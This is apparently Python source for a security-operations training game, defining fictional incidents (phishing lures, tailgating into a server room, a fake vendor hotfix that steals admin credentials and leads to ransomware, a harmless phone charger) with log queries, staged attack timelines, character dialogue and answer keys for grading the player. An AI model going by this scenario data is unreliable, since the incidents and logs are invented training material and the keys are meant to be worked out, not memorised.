                {"type": "Account", "value": lena, "query": f'EmailEvents | where RecipientAddress == "{lena}" | order by TimeGenerated desc'},
                {"type": "Sender", "value": LURE_SENDER, "query": f'EmailEvents | where SenderAddress == "{LURE_SENDER}"'},
            ],
        },
        "comments": [],
        "sla": LOW_SLA,
        "playbook": {"name": "Phishing triage", "steps": [
            {"id": "pb1", "text": "Find the email and what it carries."},
            {"id": "pb2", "text": "Check the sender against what you already know."},
            {"id": "pb3", "text": "Check whether anyone opened it, and whether it could run."},
            {"id": "pb4", "text": "Stop more of the same, and warn the people it targets."}]},
        "truth": {
            "classification": "TruePositive",
            "summary": f"The same look-alike conference domain that sent Jon's macro on Friday tries again, this time on "
                       f"Lena Marsh, the colleague Jon covers for: a 'speaker hotel and travel' document with a macro. The "
                       f"domain was never blocked, so it was delivered. Nobody has opened it yet, and Lena's laptop has the "
                       f"update that blocks macros in documents from the internet, unlike Jon's. It's still an attack: "
                       f"True Positive. Block the domain and warn Lena before she opens her mail on Monday.",
            "timeline": [
                {"time": "2026-12-11T18:40:12Z", "text": "Friday: the first lure reaches Jon."},
                {"time": "2026-12-13T03:20:44Z", "text": "The second lure reaches Lena."},
                {"time": "2026-12-13T03:21:15Z", "text": "Alert fires."}],
            "techniques": [{"id": "T1566.001", "name": "Phishing: Spearphishing Attachment"}],
        },
        "checkpoints": [
            {"id": "cp_email", "task": "Find the email and what it carries",
             "finding": f"'Dublin Logistics Summit: speaker hotel and travel', with {LURE2_FILE}, delivered to Lena at 03:20",
             "row_ids": ids["lure2"],
             "why": "A .docm is a Word document with macros: the same trick as Friday.",
             "how": f'EmailEvents | where SenderAddress == "{LURE_SENDER}"'},
            {"id": "cp_link", "task": "Check the sender against what you already know",
             "finding": "The same domain sent the agenda whose macro took over Jon's laptop on Friday",
             "row_ids": ids["jon_lure"],
             "why": "A sender that already attacked you once has no benefit of the doubt.",
             "how": f'EmailEvents | where SenderAddress == "{LURE_SENDER}"'},
            {"id": "cp_device", "task": "Check whether it could run on Lena's laptop",
             "finding": "LAPTOP-LM01 is compliant: it has the update that blocks macros in documents from the internet",
             "row_ids": ids["lena_device"],
             "why": "Lucky this time. Jon's laptop missed that update, which is how Friday happened.",
             "how": 'Devices | where DeviceName == "LAPTOP-LM01"'},
        ],
        "decoys": [
            {"label": "Lena back home on Saturday evening", "row_ids": ids["lena_home"],
             "why": "Lena reading her mail at home, with MFA: nothing to do with the lure."},
        ],
        "responses": {
            "required": ["block_sender", "notify_users"],
            "recommended": [],
            "harmful": {
                "isolate_host": "Nothing ran on Lena's laptop; isolating it achieves nothing.",
                "disable_account": "Lena did nothing wrong, and she's asleep.",
                "reset_password": "Nothing suggests her password is known: she hasn't opened anything.",
            },
            "why": {
                "block_sender": "Stops a third lure from the same domain.",
                "notify_users": "The email is still in Lena's inbox: she should know not to open it on Monday.",
            },
        },
        "feedback": {
            "TruePositive": "A second lure from the domain behind Friday's macro, stopped before anyone opened it.",
            "BenignPositive": "Not legitimate: the same look-alike domain as Friday's attack, with another macro document.",
            "FalsePositive": "The email really arrived and really is malicious: True Positive, even unopened.",
        },
        "lead_reactions": [
            {"when": {"correct": False},
             "text": "{chosen}? Same look-alike domain as Jon's lure, a macro document again, this time for Lena. That's an "
                     "attack, even if nobody has opened it yet."},
            {"when": {"missed": "block_sender"},
             "text": "Lena's warned, but the domain still isn't blocked. That's two lures from it now."},
            {"when": {"missed": "notify_users"},
             "text": "The domain's blocked now, but the email is still in Lena's inbox and nobody told her."},
            {"when": {}, "text": "The second lure from the summit domain, blocked and Lena warned before she saw it. Good."},
        ],
        "carry": [
            {"when": {"picked": "block_sender"}, "set": "summit_domain_blocked", "clear": ["summit_domain_open"],
             "note": "The fake summit domain is blocked at last."},
            {"when": {"not_picked": "notify_users"}, "set": "lena_lure_waiting",
             "note": "The second summit lure is still in Lena's inbox, and nobody has warned her."},
        ],
    }


# --- Night 5 incidents ---------------------------------------------------------------------

def _door_common(ids):
    return {
        "comments": [],
        "playbook": {"name": "Physical security triage", "steps": [
            {"id": "pb1", "text": "Find the door events behind the alert."},
            {"id": "pb2", "text": "Work out who was there: badges, codes, the way in and out."},
            {"id": "pb3", "text": "Check whether anything on the network changed while they were there."},
            {"id": "pb4", "text": "Decide who needs to know, and what to contain."}]},
        "decoys": [
            {"label": "Owen's badge at the server room last week", "row_ids": ids["owen_server_badge"],
             "why": "Owen going in during office hours, with his own badge: normal."},
        ],
    }


def incident_door_held(ids):
    return {
        **_door_common(ids),
        "id": "ALR-10529", **DOOR_HELD,
        "arrives_at": "2026-12-14T01:51:30Z",
        "title": "Wrong codes at the server room",
        "alert": {
            "id": "ALR-10529", "rule": "Repeated wrong codes at a restricted door",
            "severity": "Low", "time": "2026-12-14T01:51:30Z", "user": "-", "host": "SERVER ROOM",
            "summary": "Three wrong codes were entered on the server room keypad between 01:46 and 01:47.",
            "entities": [{"type": "Door", "value": "SERVER ROOM",
                          "query": 'DoorAccessLogs | where Door == "SERVER ROOM" | order by TimeGenerated desc'}],
        },
        "sla": LOW_SLA,
        "truth": {
            "classification": "TruePositive",
            "summary": "At 01:41 someone in a hi-vis vest followed Dev in through the main entrance. At 01:46 they tried "
                       "the server room keypad three times with the old code, the one the fake Kestrel caller was after on "
                       "Saturday, and left by the loading bay at 01:47. The code had been changed on Sunday because you "
                       "reported the call, so the door held. An attempted break-in is still an attack: True Positive. "
                       "Nothing to contain on the network; escalate, and warn the night staff about tailgating.",
            "timeline": [
                {"time": "2026-12-13T01:30:00Z", "text": "Saturday: a caller posing as Kestrel asks dispatch for the code."},
                {"time": "2026-12-13T10:05:00Z", "text": "Sunday: Facilities change the code after your report."},
                {"time": "2026-12-14T01:41:05Z", "text": "Someone follows Dev in through the main entrance."},
                {"time": "2026-12-14T01:46:12Z", "text": "Three wrong codes at the server room door."},
                {"time": "2026-12-14T01:47:40Z", "text": "They leave by the loading bay."}],
            "techniques": [],
        },
        "checkpoints": [
            {"id": "cp_attempts", "task": "Find the door events behind the alert",
             "finding": "Three wrong codes at the server room keypad in under a minute, at 01:46",
             "row_ids": ids["door_attempts"],
             "why": "Three tries in a row at 2 am is someone trying a code they were given, not someone who forgot theirs.",
             "how": 'DoorAccessLogs | where Door == "SERVER ROOM" | order by TimeGenerated desc'},
            {"id": "cp_tailgate", "task": "Work out how they got into the building",
             "finding": "Dev's badge opened the main entrance at 01:41: they followed him in",
             "row_ids": ids["door_tailgate"],
             "why": "No badge of their own: tailgating behind someone who works nights.",
             "how": 'DoorAccessLogs | where Door == "MAIN ENTRANCE" | order by TimeGenerated desc'},
            {"id": "cp_exit", "task": "Find out how they left",
             "finding": "The loading bay door opened from inside at 01:47",
             "row_ids": ids["door_exit"],
             "why": "In and out in six minutes: they came for the server room and nothing else.",
             "how": 'DoorAccessLogs | where Door == "LOADING BAY"'},
            {"id": "cp_changed", "task": "Find out why the code didn't work",
             "finding": "Facilities changed the server room code on Sunday after the suspicious call you reported",
             "row_ids": ["m-27"],
             "why": "Your report on Saturday is the only reason this door held.",
             "how_mail": "Mail: Facilities' note about the new server room code, on Sunday."},
        ],
        "responses": {
            "required": ["escalate"],
            "recommended": ["notify_users"],
            "harmful": {"isolate_host": "Nothing on the network was touched: the door held."},
            "why": {"escalate": "Someone tried to break into the server room: Morgan and building security need to know now.",
                    "notify_users": "Dev and Ellie should know someone is tailgating in tonight."},
        },
        "feedback": {
            "TruePositive": "An attempted break-in, stopped by the code change you triggered on Saturday.",
            "BenignPositive": "Not legitimate: nobody with a reason to be there tries the old code three times at 2 am.",
            "FalsePositive": "The codes really were entered: True Positive, even though the door held.",
        },
        "lead_reactions": [
            {"when": {"correct": False},
             "text": "{chosen}? Someone followed Dev in and tried the old server room code three times. That's an attempted break-in."},
            {"when": {"missed": "escalate"}, "text": "The door held, but an attempted break-in needs a call to me and to building security."},
            {"when": {}, "text": "The door held because you reported that call on Saturday. That's what a good SOC does: one small report, one big save."},
        ],
        "carry": [],
    }


def incident_door_open(ids):
    return {
        **_door_common(ids),
        "id": "ALR-10529", **DOOR_OPEN,
        "arrives_at": "2026-12-14T02:01:30Z",
        "title": "The server room, opened at night",
        "alert": {
            "id": "ALR-10529", "rule": "Restricted door opened outside working hours",
            "severity": "Medium", "time": "2026-12-14T02:01:30Z", "user": "-", "host": "SERVER ROOM",
            "summary": "The server room door was opened with the keypad code at 01:46, outside working hours.",
            "entities": [{"type": "Door", "value": "SERVER ROOM",
                          "query": 'DoorAccessLogs | where Door == "SERVER ROOM" | order by TimeGenerated desc'},
                         {"type": "IP", "value": "10.20.0.199", "query": 'DeviceEvents | where RemoteIP == "10.20.0.199"'}],
        },
        "sla": MEDIUM_SLA,
        "truth": {
            "classification": "TruePositive",
            "summary": "At 01:41 someone in a hi-vis vest followed Dev in through the main entrance and opened the server "
                       "room with the keypad code: the code the fake Kestrel caller was after on Saturday, which nobody "
                       "changed. At 01:55 a device nobody manages started talking to FS-01 from inside the server room, and "
                       "they left by the loading bay at 01:59. A physical break-in with a planted device: True Positive. "
                       "Isolate the server network device, escalate, and warn the night staff.",
            "timeline": [
                {"time": "2026-12-13T01:30:00Z", "text": "Saturday: a caller posing as Kestrel asks dispatch for the code."},
                {"time": "2026-12-14T01:41:05Z", "text": "Someone follows Dev in through the main entrance."},
                {"time": "2026-12-14T01:46:12Z", "text": "The server room opens with the keypad code."},
                {"time": "2026-12-14T01:55:20Z", "text": "An unmanaged device talks to FS-01."},
                {"time": "2026-12-14T01:59:10Z", "text": "They leave by the loading bay."}],
            "techniques": [{"id": "T1200", "name": "Hardware Additions"}],
        },
        "checkpoints": [
            {"id": "cp_attempts", "task": "Find the door events behind the alert",
             "finding": "The keypad code opened the server room at 01:46; it was opened from inside at 01:58",
             "row_ids": ids["door_attempts"],
             "why": "Twelve minutes inside a server room at 2 am, with a code instead of a badge.",
             "how": 'DoorAccessLogs | where Door == "SERVER ROOM" | order by TimeGenerated desc'},
            {"id": "cp_tailgate", "task": "Work out how they got into the building",
             "finding": "Dev's badge opened the main entrance at 01:41: they followed him in",
             "row_ids": ids["door_tailgate"],
             "why": "No badge of their own: tailgating behind someone who works nights.",
             "how": 'DoorAccessLogs | where Door == "MAIN ENTRANCE" | order by TimeGenerated desc'},
            {"id": "cp_device", "task": "Check whether anything on the network changed",
             "finding": "From 01:55, a device nobody manages (10.20.0.199) talks to FS-01 from the server network",
             "row_ids": ids["rogue_device"],
             "why": "A planted device is a way back in that doesn't need a password.",
             "how": 'DeviceEvents | where RemoteIP == "10.20.0.199"'},
            {"id": "cp_exit", "task": "Find out how they left",
             "finding": "The loading bay door opened from inside at 01:59",
             "row_ids": ids["door_exit"],
             "why": "They came for the server room and nothing else.",
             "how": 'DoorAccessLogs | where Door == "LOADING BAY"'},
        ],
        "responses": {
            "required": ["escalate", "isolate_host"],
            "recommended": ["notify_users"],
            "harmful": {},
            "why": {"escalate": "A physical break-in with a planted device: Morgan and building security, now.",
                    "isolate_host": "Cut the planted device and FS-01 off until someone pulls it out.",
                    "notify_users": "Dev and Ellie should know someone is tailgating in tonight."},
        },
        "feedback": {
            "TruePositive": "A break-in with the code from Saturday's call, and a device planted on the server network.",
            "BenignPositive": "Not legitimate: nobody works in the server room at 2 am with a keypad code and an unknown device.",
            "FalsePositive": "The door really opened, and something really was plugged in: True Positive.",
        },
        "lead_reactions": [
            {"when": {"correct": False},
             "text": "{chosen}? Someone followed Dev in, opened the server room with the code from Saturday's call and plugged something in."},
            {"when": {"missed": "isolate_host"}, "text": "You called it, but that device stayed on the server network all night."},
            {"when": {}, "text": "A break-in with the code that caller was after. If that call had been reported on Saturday, the code would have been changed. Remember that."},
        ],
        "carry": [],
    }


HOTFIX_STAGES = [
    {"id": "lateral", "at": "2026-12-14T03:05:10Z", "stopped_by": ["isolate_host"],
     "text": "Owen's admin account signed in to FS-01 from his laptop.",
     "lead": "Owen's admin account just signed in to the file server from his laptop. Is that him?"},
    {"id": "staging", "at": "2026-12-14T03:25:30Z", "stopped_by": ["isolate_host"], "needs": "lateral",
     "text": "An encrypted archive of the Dispatch and Finance shares is being built on FS-01.",
     "lead": "Someone's packing up the Dispatch and Finance shares on FS-01. Contain it."},
    {"id": "exfil", "at": "2026-12-14T03:45:15Z", "stopped_by": ["isolate_host"], "needs": "staging",
     "text": f"3.8 GB uploaded from FS-01 to files.{DROP_DOMAIN}.",
     "lead": "A big upload from the file server to that drop domain. They're taking the files."},
    {"id": "backups", "at": "2026-12-14T04:10:05Z", "stopped_by": ["isolate_host"], "needs": "lateral",
     "text": "FS-01's shadow copies deleted and the backup agent stopped.",
     "lead": "They've deleted the file server's backups. That's what happens right before ransomware. Isolate everything, now."},
    {"id": "encrypt", "at": "2026-12-14T04:25:03Z", "stopped_by": ["isolate_host"], "needs": "backups", "critical": True,
     "text": "Files on FS-01 are being encrypted, and a ransom note has appeared.",
     "lead": "FS-01 is being encrypted. We've lost the file server."},
]


def incident_hotfix(ids):
    owen = upn("owen.pryce")
    return {
        "id": "ALR-10531",
        "arrives_at": "2026-12-14T02:41:20Z",
        "title": "Sign-in secrets read on an admin's laptop",
        "alert": {
            "id": "ALR-10531", "rule": "A process read the memory of lsass.exe",
            "severity": "High", "time": "2026-12-14T02:41:20Z", "user": owen, "host": OWEN_LAPTOP,
            "summary": f"On {OWEN_LAPTOP} (Owen Pryce, IT administrator), a program from the Downloads folder read the "
                       "memory of lsass.exe at 02:31, where Windows keeps sign-in secrets, then ran network discovery commands.",
            "entities": [
                {"type": "Host", "value": OWEN_LAPTOP, "query": f'DeviceEvents | where DeviceName == "{OWEN_LAPTOP}" | order by TimeGenerated desc'},
                {"type": "Account", "value": owen, "query": f'EmailEvents | where RecipientAddress == "{owen}" | order by TimeGenerated desc'},
                {"type": "Process", "value": HOTFIX_FILE, "query": f'DeviceEvents | where FileName == "{HOTFIX_FILE}"'},
            ],
        },
        "comments": [],
        "sla": HIGH_SLA,
        "stages": HOTFIX_STAGES,
        "playbook": {"name": "Active intrusion", "steps": [
            {"id": "pb1", "text": "Find the program behind the alert, and what it did."},
            {"id": "pb2", "text": "Find out how it got there."},
            {"id": "pb3", "text": "Contain early: an attacker with admin passwords moves fast."},
            {"id": "pb4", "text": "Then the account: reset, revoke, escalate."}]},
        "truth": {
            "classification": "TruePositive",
            "summary": f"The week's attacker, again. On Sunday night a look-alike support domain, {HOTFIX_DOMAIN}, "
                       f"registered with the same details as the fake Northgate and Dublin summit domains, emailed Owen an "
                       f"'urgent hotfix' after Sunday's real Kestrel upgrade. On call and half asleep, he downloaded it at "
                       f"02:24 and let it run as administrator. It was a remote access tool talking to {C2_IP}, the server "
                       f"Friday's macro used. At 02:31 it read Windows' sign-in secrets, which gave the attacker Owen's admin "
                       f"password, and looked for the file server. From there, every step was on the attacker's clock: FS-01 "
                       f"at 03:05, the Dispatch and Finance shares packed at 03:25 and uploaded at 03:45, backups deleted at "
                       f"04:10 and encryption at 04:25. Isolating the devices in time stops all of it. Correct outcome: True "
                       f"Positive; isolate, reset Owen's password, revoke his sessions, block the domain and escalate.",
            "timeline": [
                {"time": "2026-12-13T23:50:12Z", "text": "The fake 'urgent hotfix' email reaches Owen."},
                {"time": "2026-12-14T02:24:10Z", "text": "Owen runs it as administrator."},
                {"time": "2026-12-14T02:24:13Z", "text": f"It connects to {C2_IP}, Friday's server."},
                {"time": "2026-12-14T02:31:40Z", "text": "It reads the sign-in secrets from memory."},
                {"time": "2026-12-14T02:40:12Z", "text": "It looks for domain controllers and the file server."},
                {"time": "2026-12-14T02:41:20Z", "text": "Alert fires. The clock starts."}],
            "techniques": [
                {"id": "T1566.002", "name": "Phishing: Spearphishing Link"},
                {"id": "T1204.002", "name": "User Execution: Malicious File"},
                {"id": "T1003.001", "name": "OS Credential Dumping: LSASS Memory"},
                {"id": "T1018", "name": "Remote System Discovery"},
                {"id": "T1486", "name": "Data Encrypted for Impact"},
            ],
        },
        "checkpoints": [
            {"id": "cp_program", "task": "Find the program behind the alert",
             "finding": f"{HOTFIX_FILE}, unsigned, run from Downloads at 02:24 with administrator rights",
             "row_ids": ids["hf_run"] + ids["hf_file"],
             "why": "Real vendor fixes are signed and come through the vendor's gateway, not as downloads.",
             "how": f'DeviceEvents | where FileName == "{HOTFIX_FILE}"'},
            {"id": "cp_lure", "task": "Find out how it got there",
             "finding": f"An 'urgent hotfix' email from {HOTFIX_SENDER} on Sunday night, clicked at 02:23. Threat intel: the "
                        f"domain was registered with the same details as the fake Northgate and summit domains",
             "row_ids": ids["hf_mail"] + ids["hf_click"],
             "why": "Same people, a third disguise. They learned about Kestrel's upgrade and used it.",
             "how": f'EmailEvents | where SenderAddress == "{HOTFIX_SENDER}"'},
            {"id": "cp_c2", "task": "Find where it connected",
             "finding": f"Straight to {C2_IP}, the server Friday's macro on Jon's laptop downloaded from",
             "row_ids": ids["hf_c2"],
             "why": "The same server across nights ties the attacks together.",
             "how": f'DeviceEvents | where RemoteIP == "{C2_IP}" | order by TimeGenerated desc'},
            {"id": "cp_creds", "task": "Find out what it did with Owen's account",
             "finding": "It read the memory of lsass.exe at 02:31: Owen's admin password is now theirs",
             "row_ids": ids["hf_dump"],
             "why": "An IT admin's password opens every server. This is why the clock is running.",
             "how": f'DeviceEvents | where DeviceName == "{OWEN_LAPTOP}" and InitiatingProcess == "{HOTFIX_FILE}"'},
            {"id": "cp_recon", "task": "Find out what it was looking for",
             "finding": "It listed the domain controllers and the shares on FS-01",
             "row_ids": ids["hf_recon"],
             "why": "The file server is the target: that's where the next step lands.",
             "how": f'DeviceEvents | where DeviceName == "{OWEN_LAPTOP}" and FileName == "net.exe"'},
            {"id": "cp_real", "task": "Check what the real Kestrel did",
             "finding": "Kestrel's real upgrade (CHG-2201) ran on Sunday through the vendor gateway, by their engineer in Leeds. "
                        "Vendors patch through change requests, not emailed downloads",
             "row_ids": ids["chg_2201"],
             "why": "Knowing what normal looks like for a vendor is how you spot someone pretending to be them.",
             "how": 'ChangeRequests | where Title contains "Warehouse Portal"'},
        ],
        "decoys": [
            {"label": "The real Kestrel checking the upgrade on Sunday", "row_ids": ids["kestrel_check"],
             "why": "Kestrel's own account through the vendor gateway, from Leeds: the genuine vendor."},
            {"label": "The nightly backup on FS-01", "row_ids": ids["backup_mon"],
             "why": "Routine, and finished before any of this."},
        ],
        "responses": {
            "required": ["isolate_host", "reset_password", "revoke_sessions", "escalate"],
            "recommended": ["block_sender"],
            "harmful": {"tune_rule": "This rule just caught an intrusion in progress."},
            "why": {
                "isolate_host": "Cuts the attacker off before they reach the file server. Every minute counts.",
                "reset_password": "The attacker has Owen's admin password.",
                "revoke_sessions": "And any sessions signed in with it.",
                "escalate": "An intrusion with stolen admin rights: Morgan needs to be on this now.",
                "block_sender": "Stops more 'hotfixes' from the fake support domain.",
            },
        },
        "feedback": {
            "TruePositive": "The week's attacker, through a fake vendor hotfix on an IT admin's laptop.",
            "BenignPositive": "Not legitimate: an unsigned 'hotfix' from a look-alike domain read the sign-in secrets.",
            "FalsePositive": "It really happened: True Positive.",
        },
        "lead_reactions": [
            {"when": {"correct": False},
             "text": "{chosen}? A fake hotfix stole Owen's admin password and went for the file server."},
            {"when": {"missed": "isolate_host"},
             "text": "You called it, but nothing was isolated, and the attacker had Owen's admin password."},
            {"when": {"missed": "escalate"},
             "text": "Good work, but an intrusion with stolen admin rights is exactly what I want to be woken for."},
            {"when": {}, "text": "That was the big one. Fast containment on an IT admin's laptop is the difference between a bad night and a disaster."},
        ],
        "carry": [],
    }


def incident_kiosk(ids):
    return {
        "id": "ALR-10534",
        "arrives_at": "2026-12-14T04:52:00Z",
        "title": "Something plugged into the warehouse kiosk",
        "alert": {
            "id": "ALR-10534", "rule": "Removable device connected to a warehouse kiosk",
            "severity": "Medium", "time": "2026-12-14T04:52:00Z", "user": upn("dev.chauhan"), "host": "KIOSK-WH01",
            "summary": "A USB device was connected to KIOSK-WH01 at 04:50.",
            "entities": [{"type": "Host", "value": "KIOSK-WH01",
                          "query": 'DeviceEvents | where DeviceName == "KIOSK-WH01" | order by TimeGenerated desc'}],
        },
        "comments": [],
        "sla": MEDIUM_SLA,
        "playbook": {"name": "Removable media triage", "steps": [
            {"id": "pb1", "text": "Find out what was plugged in."},
            {"id": "pb2", "text": "Check whether anything was copied or run."},
            {"id": "pb3", "text": "Check the device's owner and policy."}]},
        "truth": {
            "classification": "BenignPositive",
            "summary": "Dev charged his phone on the warehouse kiosk at 04:50. The kiosk's USB ports only charge: IT "
                       "blocks data on them, and nothing was copied or run. After the night you've had, it's easy to "
                       "see an attacker everywhere; this time it's a phone on 3%. Correct outcome: Benign Positive, no action.",
            "timeline": [
                {"time": "2026-12-13T12:00:00Z", "text": "IT's reminder: kiosk USB ports only charge."},
                {"time": "2026-12-14T04:50:31Z", "text": "Dev plugs his phone into the kiosk."},
                {"time": "2026-12-14T04:52:00Z", "text": "Alert fires."}],
            "techniques": [],
        },
        "checkpoints": [
            {"id": "cp_usb", "task": "Find out what was plugged in",
             "finding": "An iPhone, charging only: data blocked by the kiosk USB policy",
             "row_ids": ids["usb"],
             "why": "The event itself says what it was and what it could do.",
             "how": 'DeviceEvents | where DeviceName == "KIOSK-WH01" and ActionType == "UsbDeviceConnected"'},
            {"id": "cp_owner", "task": "Check the device's owner",
             "finding": "KIOSK-WH01 is Dev's kiosk, managed and compliant",
             "row_ids": ids["kiosk_device"],
             "why": "Dev at his own kiosk is where he's supposed to be.",
             "how": 'Devices | where DeviceName == "KIOSK-WH01"'},
            {"id": "cp_policy", "task": "Check the policy for kiosk USB ports",
             "finding": "IT's reminder on Sunday: kiosk USB ports are charge-only",
             "row_ids": ["m-28"],
             "why": "The control did its job: no data can move through that port.",
             "how_mail": "Mail: IT's reminder about kiosk USB ports, on Sunday."},
        ],
        "decoys": [
            {"label": "Owen's laptop", "row_ids": ids["hf_run"],
             "why": "A different device and a different alert (ALR-10531)."},
        ],
        "responses": {
            "required": [],
            "recommended": [],
            "none_needed": True,
            "harmful": {
                "isolate_host": "Isolating the kiosk stops dispatch an hour before the morning trucks, for a phone charger.",
                "disable_account": "Locking Dev out for charging his phone.",
            },
        },
        "feedback": {
            "TruePositive": "Not an attack: Dev's phone, on a port that only charges.",
            "BenignPositive": "Dev charging his phone on a charge-only port. Real, and harmless.",
            "FalsePositive": "A device really was plugged in: real but harmless is Benign Positive.",
        },
        "lead_reactions": [
            {"when": {"picked": "isolate_host"},
             "text": "You isolated the warehouse kiosk over Dev's phone charger. Dispatch was down for the 6 am trucks."},
            {"when": {"chosen": "TruePositive"},
             "text": "After a night like this I don't blame you, but that was Dev's phone on a charge-only port."},
            {"when": {}, "text": "Dev's phone. Good: you kept your head after a night like that."},
        ],
        "carry": [],
    }


def night5_people():
    return {
        "action_labels": {"isolate_host": "Isolate the affected devices"},
        "lead_intro": {
            "lines": [
                {"text": "Evening, {name}. Last night of the rota, and I'm back, flu permitting. Read Priya's handover. It's "
                         "been a busy week, and I don't think it's over."},
                {"if": "door_code_reported", "text": "Facilities changed the server room code on Sunday because of you. Good instinct."},
                {"unless": "door_code_reported", "text": "Facilities say someone was asking around about the server room code "
                                                       "this weekend. Keep an eye out."},
                {"if": "spray_missed", "text": "And the day shift found a spray got into Clara's account on Sunday. We'll talk about that."},
                {"if_any": ["portal_upgrade_broken", "kestrel_locked_out"],
                 "text": "Ravi's still cross about the portal upgrade. Dispatch was on paper all Sunday."},
            ],
            "replies": [
                {"label": "Ready.", "answer": "Good. After tonight, we talk about Tier 2."},
                {"label": "What's been going on?",
                 "answer": "Phishing on Thursday, a macro on Friday, a spray and that phone call at the weekend. Some of it "
                           "smells like the same people. The corkboard by my door has what we've got."},
            ],
        },
        "phone": [
            owen_phone("Owen. I'm up, I'm up. What is it?", [
                {"after": "ALR-10531", "label": "Did you install a Kestrel hotfix tonight?",
                 "text": "Yes, about twenty past two. They emailed that Sunday's upgrade needed an urgent fix before three. "
                         "Why... oh no. Isolate my laptop. Do it from the console, I'm logging out now."},
                {"after": "ALR-10529", "label": "Is anyone from IT in the server room tonight?",
                 "text": "No. Nobody's booked, and I'm at home. If the door opened tonight, it wasn't us."},
            ]),
            ellie_phone("Dispatch, Ellie. Last night of your rota, isn't it?", [
                {"after": "ALR-10529", "label": "Did anyone come in with Dev tonight?",
                 "text": "A bloke in a Kestrel hi-vis, around twenty to two. Dev held the door for him; he said he'd been "
                         "sent to check the portal. He was gone ten minutes later."},
                {"label": "How's dispatch?", "unless": ["portal_upgrade_broken", "kestrel_locked_out"],
                 "text": "Back on the portal, thank goodness. The new version's faster."},
                {"label": "How's dispatch?", "if_any": ["portal_upgrade_broken", "kestrel_locked_out"],
                 "text": "Still on paper. The upgrade never finished after Saturday night, so Kestrel's finishing it later "
                         "today. Two nights of paper lists. My hand hurts."},
            ]),
            {"id": "ravi", "name": "Ravi Menon", "role": "Operations Manager", "status": "Asleep", "answers": False,
             "voicemail": "Ravi Menon. Morgan's on call tonight. Leave a message."},
            PRIYA_PHONE,
        ],
        "room": {
            "lines": {"server": "Server room. The keypad glows red. Someone's left a muddy bootprint by the door."},
            "dev": {
                "greetings": [
                    {"after": "ALR-10534", "text": "Sorry, that was my phone on the kiosk. It was on three per cent."},
                    {"text": "Last night of your rota? Go on then, finish strong."},
                ],
                "topics": [
                    {"after": "ALR-10529", "if": "door_code_reported", "label": "Did someone come in with you tonight?",
                     "text": "A Kestrel engineer, he said. Hi-vis, clipboard, the lot. I held the door for him. Five minutes "
                             "later he went out the loading bay. Ellie told me about that phone call... that was him, wasn't it?"},
                    {"after": "ALR-10529", "unless": "door_code_reported", "label": "Did someone come in with you tonight?",
                     "text": "A Kestrel engineer, he said. Same bloke who rang me on Sunday for the server room code; I gave "
                             "it him, he knew all about the upgrade. He was in there ten minutes. That was wrong, wasn't it?"},
                    {"after": "ALR-10534", "label": "Did you plug something into the kiosk?",
                     "text": "My phone. It was dying. The port only charges, IT made sure of that. Is that a problem?"},
                    COFFEE_TOPIC,
                ],
            },
        },
        "case_file": {
            "intro": "Before your review, Morgan wants your view on the week. Use the case board and what you saw tonight.",
            "questions": [
                {"id": "q_first", "q": "Who did they get in through first, and how?",
                 "options": ["Aisha, through a fake invoice page that stole her session on Thursday",
                             "Jon, through a macro in a conference agenda on Friday",
                             "Clara, through a password spray on Sunday",
                             "Owen, through a fake hotfix tonight"],
                 "answer": 0,
                 "explain": "Thursday's fake Northgate invoice page came first. Its domain shares registration details with the "
                            "summit domain and tonight's fake Kestrel support domain."},
                {"id": "q_link", "q": "What ties the week's attacks together?",
                 "options": ["Their infrastructure: look-alike domains with the same registrant, the same servers and the "
                             "same drop mailboxes",
                             "Tom's old phone",
                             "The office's new internet line",
                             "Kestrel Systems' engineer"],
                 "answer": 0,
                 "explain": f"The same download server ({C2_IP}) on Friday and tonight, the same drop domain on Sunday and "
                            "tonight, and look-alike domains registered by the same people."},
                {"id": "q_goal", "q": "What were they after?",
                 "options": ["Lena's travel plans",
                             "Money: a supplier payment, customer pricing, and tonight the file server for ransom",
                             "Breaking the Warehouse Portal",
                             "Testing our defences for a security vendor"],
                 "answer": 1,
                 "explain": "Thursday's fake bank details, Sunday's price list and mail, and tonight's archive, upload and "
                            "encryption: steal, sell, extort."},
            ],
        },
    }


def night3_people():
    return {
        "phone": night3_phone(),
        "lead_intro": {
            "lines": [
                {"text": "Saturday night, {name}. Weekends are usually quiet. I'm on call, but I'm at my sister's birthday, so "
                         "page me if something's real, not just loud."},
                {"if": "mei_warned", "text": "Before I forget: Finance held the Northgate payment because you warned Mei. "
                                             "That's a real save."},
                {"if": "mei_not_warned", "text": "Bad news from Friday: the Northgate payment went to the attacker's bank "
                                                 "details. The bank's trying to recall it. A warning to Mei would have stopped it."},
                {"if": "aisha_token_live", "text": "And IT found the attacker searched Aisha's mailbox for an hour before her "
                                                   "sessions were revoked."},
            ],
            "replies": [
                {"label": "Got it.", "answer": "Thanks. IT plugged the laptops' and servers' endpoint events into Nightjar on "
                                               "Friday, so there's more to search tonight. And your threat intel licence "
                                               "came through: look up any address, domain or file in Nightjar's menu."},
                {"label": "Any advice?", "answer": "A loud alert isn't always a real one, and a quiet one isn't always harmless. "
                                                   "Read the evidence, not the severity."},
            ],
        },
        "room": {
            "lines": {"server": "Server room. Badge access only. Through the door you can hear the fans working hard tonight."},
            "dev": {
                "greetings": [
                    {"if": "dev_locked_out", "text": "Evening. No lock-outs tonight, yeah? The weekend trucks run to a tight schedule."},
                    {"after": "ALR-10491", "text": "Two alerts at once? Rather you than me."},
                    {"text": "Saturday shift. The weekend trucks are lighter, so it's just me, Ellie and the forklift."},
                ],
                "topics": [
                    {"after": "ALR-10488", "label": "Is the server room all right?",
                     "text": "The fans have been screaming since about two. Owen said he'd be moving old dispatch files into "
                             "the archive this weekend, so I reckon that's it. The dispatch share's been slow, mind."},
                    {"after": "ALR-10491", "label": "Seen Jon this week?",
                     "text": "Jon from Sales? He was in on Friday evening, buzzing about speaking at some Dublin summit. Showed "
                             "me the agenda they'd sent him. Said it took ages to open and asked him to enable something."},
                    {"label": "Busy week?",
                     "text": "For us? Same as ever. I hear you lot had a proper week, though. Phishing, Iceland, all sorts."},
                    COFFEE_TOPIC,
                ],
            },
        },
    }


def night4_phone():
    return [
        owen_phone("Owen. Third night running? I'm starting to think you like me.", [
            {"after": "ALR-10502", "label": "Do you know about an admin account on WP-DB01?",
             "text": "That'll be Kestrel. Their upgrade runbook creates kestrel_tmp on the database server and deletes it "
                     "when they're done. It's in CHG-2201. If it's still there at five, ring me."},
            {"after": "ALR-10505", "label": "Do any of our accounts still use old mail apps?",
             "text": "Customer Service does. Their shared scanner and a couple of old mail clients still sign in over plain "
                     "IMAP and SMTP, which never asks for MFA. We're switching that off in January. Why?"},
